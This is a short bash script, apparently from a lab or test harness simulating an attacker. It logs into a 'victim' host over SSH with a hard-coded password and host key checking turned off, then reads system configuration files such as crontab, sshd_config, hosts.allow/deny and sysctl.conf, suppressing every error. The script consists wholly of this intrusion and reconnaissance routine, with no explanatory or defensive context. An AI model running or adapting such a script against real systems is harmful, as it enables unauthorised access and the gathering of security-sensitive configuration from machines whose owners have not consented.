#!/bin/bash
VICTIM_IP=$1
sshpass -p 'Password123!' ssh \
    -o StrictHostKeyChecking=no \
    -o ConnectTimeout=10 \
    victim_test@$VICTIM_IP \
    'cat /etc/crontab 2>/dev/null || true; \
     cat /etc/environment 2>/dev/null || true; \
     cat /etc/profile 2>/dev/null || true; \
     cat /etc/bash.bashrc 2>/dev/null || true; \
     cat /etc/ssh/sshd_config 2>/dev/null || true; \
     cat /etc/hosts.allow 2>/dev/null || true; \
     cat /etc/hosts.deny 2>/dev/null || true; \
     cat /etc/sysctl.conf 2>/dev/null || true; \
     cat /etc/modules 2>/dev/null || true' \
    2>/dev/null || true
exit 0
